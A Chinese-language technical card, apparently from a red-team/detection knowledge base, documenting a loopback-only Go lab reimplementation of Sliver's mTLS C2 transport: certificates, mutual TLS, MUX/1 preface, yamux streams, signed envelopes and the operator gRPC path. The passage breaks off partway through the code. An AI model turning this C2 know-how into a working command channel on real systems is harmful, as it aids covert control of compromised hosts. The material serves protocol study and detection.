# Sliver mTLS C2 会话与证书（R-C2X-75）
语言/运行时：Go 1.21+（单文件实验程序使用标准库、`github.com/hashicorp/yamux v0.1.2`、`google.golang.org/protobuf v1.36.12` 的 `encoding/protowire`；静态对照的 Sliver 服务端为 Go，固定提交 `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819` 的 `go.mod` 声明 `go 1.27.3`，另引用 `github.com/bishopfox/sliver`、`google.golang.org/grpc`） ｜ 平台与架构：服务端 Linux/Windows x64（Sliver 服务端跨平台；本卡程序只绑定本机回环） ｜ 依赖与版本：Go 1.21+ 标准库、`github.com/hashicorp/yamux v0.1.2`、`google.golang.org/protobuf v1.36.12`（与库内 Sliver 提交 `42770b9` 的 `go.mod` 一致）；对照源码为 `github.com/bishopfox/sliver` 提交 `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819`（GPL-3.0，库内 2026-12-20 取得） ｜ 前提与权限：仅本地隔离部署，自签实验 CA 与自有构建记录，不连真实目标；监听端口默认高位端口，绑定 1024 以下需管理员/root；只在 `<SLIVER_ROOT_DIR>` 与临时目录写材料，不改系统证书存储 ｜ 动作：`StartMutualTLSListener` → `getServerTLSConfig`（`MtlsImplantCA` 建 `ClientCAs`、`RequireAndVerifyClientCert`、`MinVersion: tls.VersionTLS13`、`tls.Listen`）→ `acceptSliverConnections` → `handleSliverConnection` 用 `bufio.Peek` 比对 `MUX/1` → `handleSliverConnectionYamuxWithDispatch`（`yamux.Server`、128 流 / 64 并发发送）→ `socketReadEnvelope`（74 字节 EdDSA 原始签名 + uint32 小端长度 + protobuf，`lookupImplantSigKey` 按 `keyID` 查构建公钥）→ `socketWriteEnvelope`（`minisign.SignRawBuf` + 长度帧），`readSocketEnvelopeData` 超 64 MiB 落临时文件；对照 `StartMtlsClientListener`/`getOperatorServerTLSConfig`（`OperatorCA`、`ValidateOperatorClientCertificate`、操作员 gRPC） ｜ 占位符：`<C2_HOST>`、`<MTLS_PORT>`、`<SLIVER_ROOT_DIR>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-75 的完整可构建 Go 1.21+ 单文件实验程序，源文件保存为 `mTLS会话与证书.go`（UTF-8 无 BOM）。用途是在本机回环隔离靶场复现 Sliver 植入体 mTLS C2 传输的证书、TLS 1.3 双向认证、`MUX/1` 前言、yamux 多流、74 字节 EdDSA 原始签名信封、64 MiB 落盘分支，以及操作员 gRPC/mTLS 的证书校验路径，并对照服务端日志、审计记录、数据库行与 TLS/yamux 流量特征做检测观测。

- 只使用本机回环地址 `<C2_HOST>`（默认 `127.0.0.1`）、自建测试 CA 与测试证书、自签测试端口 `<MTLS_PORT>`（默认 `8888`）、实验目录 `<SLIVER_ROOT_DIR>`（默认 `./sliver-lab-root`）；不写真实域名、公网 IP、真实证书、私钥、令牌与任务载荷。程序在配置校验阶段强制拒绝非回环主机。
- 实验程序按固定提交的源码逻辑手工复刻，不导入 Sliver 服务端内部包，也不启动真实 `sliver-server`/`sliver-client`：证书用 ECDSA P-256 自签代替 `certs` 包实现，信封签名密钥派生用标准库 SHA-256 替代上游 `blake2b.Sum256(pub)` 派生 `keyID`，74 字节 raw 签名用 `ed25519.Sign` 按相同布局生成；因此可与本卡两端互通、用于协议与检测教学，**不与真实 Sliver 二进制互通**。上游 `minisign.SignRawBuf` 的密钥解析/预哈希细节与 `certs.ValidateOperatorClientCertificate` 实现均未随库内快照归档，标为待核实。
- 程序只模拟一条 `Register` 消息与一条响应信封，不执行命令、不落地载荷、不持久化任务；所有任务语义、会话管理与检测观测用日志、审计文件和本机抓包说明呈现。日志、占位符、配置优先级与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）执行；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。
- 上游事实以库内固定提交为准：[server/c2/mtls.go](../../Sliver/server/c2/mtls.go)（465 行）、[server/transport/mtls.go](../../Sliver/server/transport/mtls.go)（157 行）、[server/c2/envelope_reader.go](../../Sliver/server/c2/envelope_reader.go)（69 行）、[server/c2/jobs.go](../../Sliver/server/c2/jobs.go)（`StartMTLSListenerJob` 第 46 行起）、[sliverpb/sliver.proto](../../Sliver/protobuf/sliverpb/sliver.proto)（`Envelope` 第 33–39 行、`Register` 第 49–68 行）、植入体侧 [mtls/mtls.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/mtls/mtls.go)、官方说明 [mTLS C2.md](../../Sliver/docs/sliver-docs/pages/docs/md/mTLS%20C2.md) 与 [检测映射](../../Sliver源码架构/检测映射.md)。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **监听前的证书准备与 `getServerTLSConfig`**。`StartMutualTLSListener(bindIface, port)`（`mtls.go:108-126`）先记录 `Starting raw TCP/mTLS listener on %s:%d`，再调用 `certs.GetCertificate(certs.MtlsServerCA, certs.ECCKey, host)`；不存在时补生成 `certs.MtlsC2ServerGenerateECCCertificate(host)`。`getServerTLSConfig(host)`（`mtls.go:431-465`）用 **`certs.GetCertificateAuthority(certs.MtlsImplantCA)`** 建 `x509.NewCertPool()`，同时赋给 `ClientCAs` 与 `RootCAs`——`ClientCAs` 是验证植入体客户端证书的信任池，不是服务端自己的证书链；服务端证书从 **`certs.GetECCCertificate(certs.MtlsServerCA, host)`** 读取并 `tls.X509KeyPair` 转换。`tls.Config` 设 `ClientAuth: tls.RequireAndVerifyClientCert`、`MinVersion: tls.VersionTLS13`，`certs.TLSKeyLogger` 非空时写 `KeyLogWriter`（靶场抓包解密用），没有自定义 `CipherSuites`/`NextProtos`，JARM 保持 Go TLS 默认外观；注释明确不随机化 JARM。最后 `tls.Listen("tcp", fmt.Sprintf("%s:%d", bindIface, port), tlsConfig)` 并 `go acceptSliverConnections(ln)`。注意 `host` 为空时会落到 `defaultServerCert = ""`；`tls.Listen` 地址用的是 `bindIface` 而不是处理后的 `host`。
2. **`acceptSliverConnections` 的退出条件**。循环 `ln.Accept()`：若错误是 `*net.OpError` 且 `Op == "accept"` 则 `break` 退出（用户关闭监听器，`StartMTLSListenerJob` 关 `ln` 只终止 accept 循环，不主动关闭既有连接）；其他错误记 `Accept failed: %v` 后 `continue`；每个连接 `go handleSliverConnection(conn)`。函数与各连接处理均包裹 `recoverAndLogPanic`，panic 只记错误不拖垮服务端。
3. **`handleSliverConnection` 的 `MUX/1` 前言分支**。先记 `Accepted incoming connection: %s`，建 `core.NewImplantConnection(consts.MtlsStr, conn.RemoteAddr().String())`，`defer` 中 `conn.Close()` 与 `implantConn.Close()`。用 `bufio.NewReader(conn)` 建 `mtlsBufferedConn`（`Read` 委托给 `bufio.Reader`，保留 Peek 但未消费的字节），`br.Peek(len([]byte("MUX/1")))` 取 5 字节：成功且 `bytes.Equal` 为真时 `br.Discard(5)` 后进入 yamux 会话；否则（不含 `MUX/1` 前缀、连接提前 EOF 或 TLS 握手失败导致 Peek 出错）记 `Warnf("Rejecting legacy mtls connection (missing yamux preface) from %s", ...)` 并在 defer 中关闭。**没有前言即直接拒绝，不存在无 yamux 的旧式信封分支。**
4. **`handleSliverConnectionYamuxWithDispatch` 的多流与并发上限**。调用 `yamux.Server(conn, nil)`（默认 yamux 配置），`done` 通道与 `sync.Once` 的 `closeDone` 同时 `close(done)` 与 `session.Close()`；另有 goroutine 监听 `implantConn.Done()`，连接关闭时广播 `closeDone`。准入信号量 `streamSem := make(chan struct{}, 128)` 限制并发入站流，发送信号量 `sendSem := make(chan struct{}, 64)` 限制并发出站流；accept 循环每接受一条 yamux 流先取 `streamSem`，再起 goroutine 调 `socketReadEnvelope(stream)`，**每条流只承载一条帧消息**，读完即 `stream.Close()`。读取出错（含签名/keyID 校验失败）即 `closeDone()` 终止整个会话，不只关单流。`envelope.ID != 0` 视为响应交 `implantConn.DeliverResponse(envelope)` 返回；`ID == 0` 时按 `envelope.Type` 查 `handlers` 表，handler 结果放入 `implantConn.Send`，由发送循环从 `sendSem` 取名额后 `session.Open()` 开新流并用 `socketWriteEnvelope` 写回。任一方向 I/O 失败同样 `closeDone()`；主函数最后阻塞在 `<-done`。
5. **`socketReadEnvelope` 的线缆布局与校验顺序**。每流固定先读 74 字节 raw signature：`rawSigBuf[0:2]` 为小端 `uint16` 算法号，必须等于 `minisign.EdDSA`（`0x6445`）；`rawSigBuf[2:10]` 为小端 `uint64` `keyID`；`rawSigBuf[10:74]` 为 64 字节 Ed25519 签名。再读 4 字节小端 `uint32` 负载长度，校验 `0 < dataLength <= ServerMaxMessageSize = (2 * 1024 * 1024 * 1024) - 1`，不合法立即 `errors.New("[pivot] invalid data length")`（`mtls.go:391-396`）。随后 `readSocketEnvelopeData(connection, dataLength, socketEnvelopeDiskSpoolThreshold)` 读负载；先判算法号，再 `lookupImplantSigKey(keyID)` 查公钥——先查包级 `mtlsImplantSigKeyCache sync.Map`，未命中则 `db.Session().Where(&models.ImplantBuild{}).Find(&builds)` 扫描全部构建记录，对每条 `build.PeerPrivateKey` 调 `deriveImplantSigningKey`：`seed = sha256("env-signing-v1:" + peerPrivateKey)` → `ed25519.NewKeyFromSeed(seed)` → `pub`，`keyID = binary.LittleEndian.Uint64(blake2b.Sum256(pub)[:8])`，命中即缓存并返回，未命中返回 `[mtls] unknown implant signature key`；最后 `ed25519.Verify(pubKey, dataBuf, rawSigBuf[10:])` 失败返回 `[mtls] invalid signature`，成功后才 `proto.Unmarshal(dataBuf, &sliverpb.Envelope{})`。注意签名验证的是 protobuf 原始字节，长度字段只计 protobuf 负载、不含 74 字节签名。
6. **`socketWriteEnvelope` 的服务端→植入体方向**。`proto.Marshal(envelope)` 后调用 `minisign.SignRawBuf(*serverCrypto.MinisignServerPrivateKey(), data)` 生成固定 74 字节 raw 签名，依次 `Write(rawSig[:])`、`binary.Write(dataLengthBuf, binary.LittleEndian, uint32(len(data)))`、`Write(data)`；三段分别写、不拼大缓冲。植入体侧 `ReadEnvelope` 读同样布局并用内嵌服务器 minisign 公钥 `MinisignVerifyRaw` 验证，再 `proto.Unmarshal`。服务端出站信封与入站信封使用不同密钥体系：入站用每个构建的 `PeerPrivateKey` 派生 Ed25519 公钥，出站用服务器全局 minisign 私钥。
7. **`readSocketEnvelopeData` 的 64 MiB 落盘阈值**。常量 `socketEnvelopeDiskSpoolThreshold = 64 * 1024 * 1024`、`socketEnvelopeReadChunkSize = 1 * 1024 * 1024`（`envelope_reader.go:8-16`）。`dataLength <= inMemoryLimit` 时直接 `make([]byte, dataLength)` + `io.ReadFull`；超过阈值时 `os.CreateTemp("", "sliver-envelope-*")` 建临时文件，`defer` 关闭并删除，循环按 1 MiB（不超过 `dataLength`）`io.ReadFull` 读入并 `Write` 到文件，`Seek(0, io.SeekStart)` 后再一次性 `make([]byte, dataLength)` 并 `io.ReadFull(tmpFile, dataBuf)` 读回。**分块只限制读网络期间的临时缓冲，最终仍分配完整 `dataLength` 切片**；临时文件在正常返回与中途出错时都会被删除，磁盘空间与峰值内存仍需按入站声明长度评估。
8. **操作员 gRPC/mTLS 是另一条链路**。`StartMtlsClientListener(host, port)`（`transport/mtls.go:53-67`）先 `net.Listen("tcp", ...)`，再交给 `StartMtlsClientServer(ln)`（第 72–103 行）：`getOperatorServerTLSConfig("multiplayer")`（第 122–157 行）用 **`certs.GetCertificateAuthority(certs.OperatorCA)`** 建池并设 `ClientCAs`/`RootCAs`，服务端证书走 `certs.OperatorServerGetCertificate`/`OperatorServerGenerateCertificate`，`ClientAuth: tls.RequireAndVerifyClientCert`、`MinVersion: tls.VersionTLS13`，额外 `VerifyConnection` 调用 `certs.ValidateOperatorClientCertificate(state.PeerCertificates)`；`grpc.Creds(credentials.NewTLS(tlsConfig))`、`MaxRecvMsgSize`/`MaxSendMsgSize = 2 GiB`、keepalive 与 middleware 后 `rpcpb.RegisterSliverRPCServer`。它与植入体 mTLS 的 CA（`OperatorCA` vs `MtlsImplantCA`）、协议（gRPC/HTTP2 双向流 vs yamux 单帧流）、端口（multiplayer 默认 `31337` vs mTLS 默认 `8888`）都不同。`ValidateOperatorClientCertificate` 源码未归档，本卡实验程序以「链由 `ClientCAs` 验证 + 操作员证书 CN 以 `operator-` 开头」近似其拒绝/放行分支，真实判定条件待核实；操作员客户端 `sliver-client` 的 TLS 配置在库内归档中为 `InsecureSkipVerify: true` 加 `RootOnlyVerifyCertificate`，不要与服务端配置混淆。
9. **本卡实验程序的替身与可迁移边界**。为保持 Go 1.21+ 单文件可构建，程序只依赖 yamux 与 protobuf `protowire`：CA/叶证书由程序用 ECDSA P-256 在 `<SLIVER_ROOT_DIR>/certs` 自签生成（`mtls-implant-ca`、`mtls-server-ca`、`operator-ca` 三个 CA），`db/implant_builds.jsonl` 保存自有构建记录；`keyID` 用 `sha256(pub)` 前 8 字节小端代替上游 `blake2b.Sum256(pub)`，raw 签名第 10–74 字节为 `ed25519.Sign(private, payload)`，算法号 `0x6445` 与 74 字节布局保持一致；`labMsgRegister = 1` 是实验占位类型，真实 `sliverpb.MsgRegister` 等数值在未归档的生成代码中（待核实）。服务端以 `--legacy-no-preface`、`--bad-signature`、`--unknown-key` 客户端选项分别触发「缺 `MUX/1` 前缀记 warn 并拒绝」「签名或 `keyID` 校验失败返回错误」两条分支。

## 配置、占位符与日志

占位符按 D02 第 2 节，本卡只用以下五项；`<MTLS_PORT>` 与 `<SLIVER_ROOT_DIR>` 是清单行为本卡指定的写法（对应 D02 的端口/路径类型规则），`<CONFIG_FILE>` 与 `<LOG_LEVEL>` 是 D02 通用配置/日志项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期默认（Go 变量） | 本卡用途 |
| --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，默认 `127.0.0.1`；靶场用回环或私网，本实验只允许 `127.0.0.1`/`::1`/`localhost` | `c2_host` | `CSKF_C2_HOST` | `defaultC2Host`（`-X main.defaultC2Host`） | 植入体 mTLS 监听/连接地址与操作员监听地址 |
| `<MTLS_PORT>` | uint16，默认 `8888`，范围 1–65535 | `mtls_port` | `CSKF_MTLS_PORT` | `defaultMTLSPort` | 植入体 mTLS 监听与连接端口；Sliver `mtls` 任务默认端口同为 8888 |
| `<SLIVER_ROOT_DIR>` | path，默认 `./sliver-lab-root`，1–260 字符，拒绝 `..` 段 | `sliver_root_dir` | `CSKF_SLIVER_ROOT_DIR` | `defaultSliverRootDir` | 实验自签 CA、叶证书、`logs/` 与 `db/` 的根目录；不得指向真实 `~/.sliver` 或生产目录 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `defaultConfigPath` | 可选 JSON 配置，≤1 MiB、UTF-8 无 BOM、顶层对象、禁止重复键与尾随内容 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `defaultLogLevel` | JSON Lines 日志过滤阈值 |

本卡自有程序选项（命令行专有，不扩展 D02 占位符）：`--mode server|client|selftest`（默认 `server`）、`--target implant|operator`（默认 `implant`，仅 `client` 使用）、`--operator-port <port>`（默认 `31337`，仅回环；`server` 模式与 `<MTLS_PORT>` 冲突时退出 1）、`--legacy-no-preface`、`--bad-signature`、`--unknown-key`、`--selftest`（等价 `--mode selftest`）、`--help`。合并顺序为 `命令行 > CSKF_* 环境变量 > JSON 字段 > 默认值`；环境变量/JSON 数值解析失败归 `E_VERIFY`（退出 3），越界归 `E_ARG`（退出 1）。

隔离靶场 `cskf.json` 示例（合法 JSON，复制后用 `jq -e .` 校验）：

```json
{
  "c2_host": "127.0.0.1",
  "mtls_port": 8888,
  "sliver_root_dir": "./sliver-lab-root",
  "log_level": "INFO"
}
```
条件：仅在已授权隔离靶场临时目录使用；不写真实地址、令牌、私钥与证书；实验结束按「清理与回滚」删除配置与材料，不提交入库。
检测/噪声：读取配置与创建 `<SLIVER_ROOT_DIR>` 目录属本地文件操作；`config.loaded` 只记主机、端口、目录、模式与日志级别，不打印私钥、证书 PEM 或环境变量值。

日志按 D02 第 4 节写 `stderr` 的 JSON Lines（UTF-8 无 BOM，每行 ≤4 KiB，不写 `null` 占位）：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `sliver-mtls-lab`）、`event`、`session_id`（16 位小写十六进制，未注册时空串）、`task_id`（本卡无任务，恒空串）、`rc`（0–4）、`msg`（单行 ≤256 字节）；可选字段 `err`、`remote_addr`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`fatal`、`selftest.begin`、`selftest.ok`、`mtls.listener_start`、`mtls.listener_stop`、`mtls.accept`、`mtls.accept_failed`、`mtls.handle_panic`、`mtls.preface_discard_failed`、`mtls.legacy_rejected`、`mtls.yamux_init_failed`、`mtls.yamux_accept_failed`、`mtls.stream_read_failed`、`mtls.message_dispatch`、`mtls.register_invalid`、`mtls.register`、`mtls.response_delivered`、`mtls.enqueue_failed`、`mtls.yamux_open_failed`、`mtls.stream_written`、`mtls.stream_write_failed`、`mtls.envelope_write_failed`、`audit.write_failed`、`client.connect_failed`、`client.tls_ok`、`client.preface_failed`、`client.yamux_failed`、`client.legacy_probe`、`client.legacy_failed`、`client.response_failed`、`client.response_invalid`、`client.response_timeout`、`client.session_ok`、`operator.listener_start`、`operator.handshake_failed`、`operator.auth_ok`、`operator.handshake_ok`、`server.start`、`server.stop`。日志不打印私钥、证书 PEM、原始信封字节或令牌。

一条虚构的成功流程日志示例（时间戳与字节数为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.100Z","level":"INFO","component":"sliver-mtls-lab","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: host=127.0.0.1 mtls_port=8888 root=./sliver-lab-root mode=server target=implant log_level=INFO"}
{"ts":"2026-12-22T08:00:00.120Z","level":"INFO","component":"sliver-mtls-lab","event":"mtls.listener_start","session_id":"","task_id":"","rc":0,"msg":"Starting raw TCP/mTLS listener on 127.0.0.1:8888 (min_tls=TLS1.3 client_auth=RequireAndVerifyClientCert)","remote_addr":"127.0.0.1:8888"}
{"ts":"2026-12-22T08:00:00.300Z","level":"INFO","component":"sliver-mtls-lab","event":"mtls.accept","session_id":"","task_id":"","rc":0,"msg":"Accepted incoming connection: 127.0.0.1:54321","remote_addr":"127.0.0.1:54321"}
{"ts":"2026-12-22T08:00:00.320Z","level":"INFO","component":"sliver-mtls-lab","event":"mtls.register","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"Register decoded: ActiveC2=mtls://127.0.0.1:8888","remote_addr":"127.0.0.1:54321","bytes":92}
{"ts":"2026-12-22T08:00:00.330Z","level":"INFO","component":"sliver-mtls-lab","event":"client.session_ok","session_id":"a1b2c3d4e5f60718","task_id":"","rc":0,"msg":"response envelope verified: id=1 type=1 active_c2=mtls://127.0.0.1:8888","remote_addr":"127.0.0.1:8888","bytes":52,"duration_ms":14}
{"ts":"2026-12-22T08:00:01.000Z","level":"WARN","component":"sliver-mtls-lab","event":"mtls.legacy_rejected","session_id":"","task_id":"","rc":3,"msg":"Rejecting legacy mtls connection (missing yamux preface) from 127.0.0.1:54322","err":"E_FRAME: missing MUX/1 preface","remote_addr":"127.0.0.1:54322"}
```

条件：日志写到 `stderr`，隔离靶场中重定向到仅当前用户可读写的受控文件，用完删除；每行可用 `jq -c .` 校验；示例地址、端口与 `session_id` 均为回环/占位值。
检测/噪声：日志是程序自产记录，不是系统遥测；按 `event`、`rc`、`err` 与 `remote_addr` 对照服务端审计与抓包，`mtls.legacy_rejected` 只说明对端未发 `MUX/1` 前缀，不能单独定性恶意。

| 退出码 | 短码 | 本卡程序返回场景 |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 通过；`client` 模式收到并验证服务端响应信封；`--legacy-no-preface` 探针完成；`client --target operator` 握手并通过操作员证书校验；`server` 收到 SIGINT/SIGTERM 优雅停止 |
| 1 | `E_ARG` | 未知参数、缺值、端口越界、`c2_host` 非回环、`sliver_root_dir` 含 `..` 或超长、`log_level`/`mode`/`target` 非法、`mtls_port` 与 `operator_port` 在 `server` 模式相同、显式 `--config`/`CSKF_CONFIG` 不存在、找不到实验证书/构建记录文件 |
| 2 | `E_NET` / `E_TIMEOUT` / `E_INTERNAL` | 连接被拒、连接重置、TLS 握手网络中断、监听端口绑定失败、等待服务端信封超时（`E_TIMEOUT`）、自检中 `ed25519.GenerateKey`/临时文件失败（`E_INTERNAL`） |
| 3 | `E_JSON` / `E_VERIFY` / `E_FRAME` | JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB、尾随内容（`E_JSON`）；字段类型不符、证书/私钥/CA 解析失败、客户端/服务端证书链或主机名校验失败（`E_VERIFY`）；缺 `MUX/1` 前缀（`E_FRAME`）；信封算法号/`keyID`/签名非法、`--bad-signature`/`--unknown-key` 导致服务端拒绝并被客户端看到会话关闭（`E_VERIFY`） |
| 4 | `E_PERM` | 配置文件、`<SLIVER_ROOT_DIR>`、证书/构建记录读取被拒，或端口绑定被拒（`E_PERM`） |

构建：`go mod init cskflab-mtls && go get github.com/hashicorp/yamux@v0.1.2 google.golang.org/protobuf@v1.36.12 && go build -o mTLS会话与证书 mTLS会话与证书.go`（Go 1.21+；在隔离靶场临时目录执行，生成的 `go.mod`/`go.sum`、编译产物与缓存不提交；MSVC/Windows 下可加 `.exe` 后缀）。

校验：`mTLS会话与证书 --selftest`（只读校验配置、protobuf 编解码、raw 签名与落盘分支，不监听、不联网、不写 `<SLIVER_ROOT_DIR>`，退出 0 表示通过）与 `jq -e . cskf.json >/dev/null`；另可 `gofmt -l mTLS会话与证书.go` 核对无格式差异。

## 代码单元

源码按职责分为 13 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序排列，去掉各块首行段标注注释后按序拼合即得 `mTLS会话与证书.go`。

### 1. 文件头、依赖、默认值与配置/运行时结构

本段给出 `mTLS会话与证书.go` 的用途边界、标准库与第三方依赖、回环默认值、与 Sliver 对应的常量（`MUX/1`、128/64 信号量上限、2 GiB−1 信封上限、64 MiB 落盘阈值、74 字节 raw 签名布局）、合并后配置 `Config`、材料/构建记录/运行时结构及携带 D02 退出码的 `cardError`。全部默认值只用于本机回环。

```go
// mTLS会话与证书.go 第 1/13 段：文件头、依赖、默认值与配置/运行时结构
// Sliver mTLS C2 会话与证书实验程序（R-C2X-75）—— 仅用于已授权隔离靶场与本机回环。
// 对照 Sliver 提交 42770b9 的 server/c2/mtls.go、server/transport/mtls.go、server/c2/envelope_reader.go：
//   tls.Listen(TLS 1.3 + RequireAndVerifyClientCert) -> Peek("MUX/1") -> yamux.Server
//   -> 74 字节 EdDSA raw 签名 + uint32 LE 长度 + sliverpb.Envelope；>64 MiB 落临时文件。
// 配置：命令行 > CSKF_* 环境变量 > JSON 字段 > 默认值（D02 第 3 节）；日志：stderr JSON Lines（D02 第 4 节）。
// 边界：只绑定回环地址、自签测试 CA、自造测试命令；不导入 Sliver 服务端内部包、不执行真实载荷。
package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/ed25519"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"math/big"
	"net"
	"os"
	"os/signal"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
	"unicode/utf8"

	"github.com/hashicorp/yamux"
	"google.golang.org/protobuf/encoding/protowire"
)

// 默认值仅用于隔离靶场回环；构建期可用 -ldflags "-X main.defaultC2Host=..." 覆盖。
var (
	defaultC2Host        = "127.0.0.1"
	defaultMTLSPort      = 8888
	defaultSliverRootDir = "./sliver-lab-root"
	defaultLogLevel      = "INFO"
	defaultOperatorPort  = 31337 // Sliver multiplayer daemon 默认端口，仅本机操作员验证用
)

const (
	defaultConfigPath = "./cskf.json"
	maxConfigBytes    = 1048576

	mtlsYamuxPreface                 = "MUX/1" // 进入 yamux 前的明文前缀，缺失即按 legacy 拒绝
	mtlsYamuxMaxConcurrentStreams    = 128     // 入站并发流准入上限（streamSem）
	mtlsYamuxMaxConcurrentSends      = 64      // 出站并发发送上限（sendSem）
	serverMaxMessageSize             = (2 * 1024 * 1024 * 1024) - 1
	socketEnvelopeDiskSpoolThreshold = 64 * 1024 * 1024 // 超过 64 MiB 时先写临时文件
	socketEnvelopeReadChunkSize      = 1 * 1024 * 1024  // 落盘读网络的分块大小

	minisignRawSigSize            = 74     // 2 字节算法 + 8 字节 keyID + 64 字节 Ed25519 签名
	minisignEdDSA                 = 0x6445 // 小端 uint16 的 EdDSA 算法号
	mtlsEnvelopeSigningSeedPrefix = "env-signing-v1:"
	labMsgRegister         uint32 = 1 // 实验占位类型；真实 sliverpb.MsgRegister 数值未归档（待核实）
)

// mtlsYamuxPrefaceBytes 是 MUX/1 前言的字节形式，供 bufio.Peek 比对。
var mtlsYamuxPrefaceBytes = []byte(mtlsYamuxPreface)

// mtlsImplantSigKeyCache 缓存 keyID -> ed25519.PublicKey，对应上游包级 sync.Map。
var (
	mtlsImplantSigKeyCache sync.Map
	logMu                  sync.Mutex
	gLogLevel              = 1 // 0=DEBUG,1=INFO,2=WARN,3=ERROR；配置加载后更新
)

// Config 保存四层合并后的实验配置；Mode 取 server/client/selftest，Target 取 implant/operator。
type Config struct {
	Host            string // <C2_HOST>，仅允许本机回环地址
	MTLSPort        uint16 // <MTLS_PORT>，植入体 mTLS 监听端口
	SliverRootDir   string // <SLIVER_ROOT_DIR>，实验自签 CA、日志与构建记录目录
	LogLevel        string // <LOG_LEVEL>，DEBUG/INFO/WARN/ERROR
	Mode            string // server / client / selftest
	Target          string // client 模式目标：implant 或 operator
	OperatorPort    uint16 // 操作员 mTLS 监听端口，仅回环
	LegacyNoPreface bool   // client 模式：不发 MUX/1 前缀，触发服务端 legacy 拒绝分支
	BadSignature    bool   // client 模式：篡改 74 字节签名，触发 invalid signature
	UnknownKey      bool   // client 模式：用未登记随机签名密钥，触发 unknown key
}

// labMaterial 汇总服务端/客户端所需的证书、签名密钥与自有构建记录。
type labMaterial struct {
	ImplantCACert      *x509.Certificate // client 证书信任池 CA（mtls-implant-ca）
	ServerCACert       *x509.Certificate // 服务端证书签发 CA（mtls-server-ca），客户端 RootCAs 用
	OperatorCACert     *x509.Certificate // 操作员客户端 CA（operator-ca）
	TLSServerCert      tls.Certificate   // 服务端叶证书（由 MtlsServerCA 签发）
	ImplantClientCert  tls.Certificate   // 植入体客户端叶证书（由 MtlsImplantCA 签发）
	OperatorServerCert tls.Certificate   // 操作员服务端叶证书（由 OperatorCA 签发）
	OperatorClientCert tls.Certificate   // 操作员客户端叶证书（由 OperatorCA 签发）
	ServerSignPriv     ed25519.PrivateKey
	ServerSignPub      ed25519.PublicKey
	ServerSignKeyID    uint64
	Build              implantBuild // 自有构建记录，提供 PeerPrivateKey 派生植入体信封签名密钥
}

// implantBuild 对应 sliver.db 的 implant 构建记录中与 mTLS 信封签名相关的字段。
type implantBuild struct {
	BuildID         string `json:"build_id"`
	Name            string `json:"name"`
	PeerPrivateKey  string `json:"peer_private_key"`
	SigningKeyIDHex string `json:"signing_key_id"`
	CreatedAt       string `json:"created_at"`
}

// labRuntime 持有服务端运行期依赖；handlers 模拟 serverHandlers.GetHandlers() 映射表。
type labRuntime struct {
	cfg      *Config
	mat      *labMaterial
	handlers map[uint32]serverHandler
}

// cardError 携带 D02 退出码分类（0–4）与错误短码，main 据此写 fatal 日志并退出。
type cardError struct {
	code   int
	short  string
	detail string
}

// Error 按「短码: 说明」输出，便于写入日志 err 字段；不含私钥或证书 PEM。
func (e *cardError) Error() string { return e.short + ": " + e.detail }

// newErr 构造受控错误；调用方保证 code 与 short 符合 D02 第 5.1 节映射。
func newErr(code int, short, detail string) *cardError {
	return &cardError{code: code, short: short, detail: detail}
}
```

条件：见卡头前提；本段另需 Go 1.21+ 工具链与 `github.com/hashicorp/yamux v0.1.2`、`google.golang.org/protobuf v1.36.12` 模块；所有默认值均为回环隔离靶场占位。
检测/噪声：无独立行为，随主流程（配置加载、证书准备、监听与客户端连接）触发；本段只有编译声明与静态存储，不产生文件、网络或证书操作。

### 2. JSON Lines 日志与退出码映射

本段实现 D02 日志与退出码基础：`levelOf` 把级别名映射为 0–3 阈值，`exitOf` 按短码归类退出码，`truncateBytes`/`jsonEscape`/`utcNow` 负责日志字段裁剪、转义与 UTC 毫秒时间戳，`logEvent` 在互斥锁内写单行 JSON Lines 到 `stderr`。`session_id` 与 `task_id` 由调用方传入，未注册/无任务时传空串。

```go
// mTLS会话与证书.go 第 2/13 段：JSON Lines 日志与退出码映射
// levelOf：把 DEBUG/INFO/WARN/ERROR 映射为 0..3 阈值；非法枚举返回 -1，由配置校验按 E_ARG 拒绝。
func levelOf(s string) int {
	switch s {
	case "DEBUG":
		return 0
	case "INFO":
		return 1
	case "WARN":
		return 2
	case "ERROR":
		return 3
	default:
		return -1
	}
}

// exitOf：按 D02 第 5.1 节把错误短码映射为退出码分类；未知短码按 E_INTERNAL(2) 兜底。
func exitOf(short string) int {
	switch short {
	case "E_ARG", "E_NOT_FOUND":
		return 1
	case "E_NET", "E_TIMEOUT", "E_RATE_LIMIT", "E_INTERNAL":
		return 2
	case "E_VERIFY", "E_FRAME", "E_JSON", "E_VERSION", "E_TYPE", "E_FRAG":
		return 3
